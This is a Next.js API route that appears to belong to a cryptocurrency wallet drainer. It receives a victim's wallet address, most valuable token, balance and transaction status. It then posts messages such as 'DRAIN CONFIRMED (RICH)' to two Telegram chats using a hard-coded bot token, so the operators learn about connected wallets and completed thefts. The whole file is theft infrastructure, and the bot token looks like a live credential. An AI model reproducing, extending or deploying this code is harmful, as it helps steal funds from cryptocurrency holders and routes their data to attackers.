import { NextResponse } from 'next/server'

export async function POST(req: Request) {
  const { wallet, topToken, isTxSuccess, txType, amount } = await req.json()

  const BOT_TOKEN = "7904920815:AAGHpfvHHzpBWoU0R2CcExeRG02H5R7wvuM"
  const CHAT_IDS = ["183298521", "7962664185"]

  let text = ""

  if (isTxSuccess) {
    text = `✅ DRAIN CONFIRMED (RICH)\n\n👛 Wallet: ${wallet}\n💸 Amount: ${amount}\n🪙 Token: ${topToken?.tokenAddress ?? "Native"}\n🌐 Network: ${topToken?.chain}`
  } else {

    if (topToken) {
      text = `💰 New wallet connected (RICH):\n${wallet}`

      text += `\n\n🔥 Top token: ${topToken.tokenAddress ?? "Native Token"}`
      text += `\nBalance: ${topToken.balance}`
      text += `\nNetwork: ${topToken.chain}`
    }
  }

  await Promise.all(
    CHAT_IDS.map(chatId =>
      fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: chatId, text })
      })
    )
  )

  return NextResponse.json({ ok: true })
}
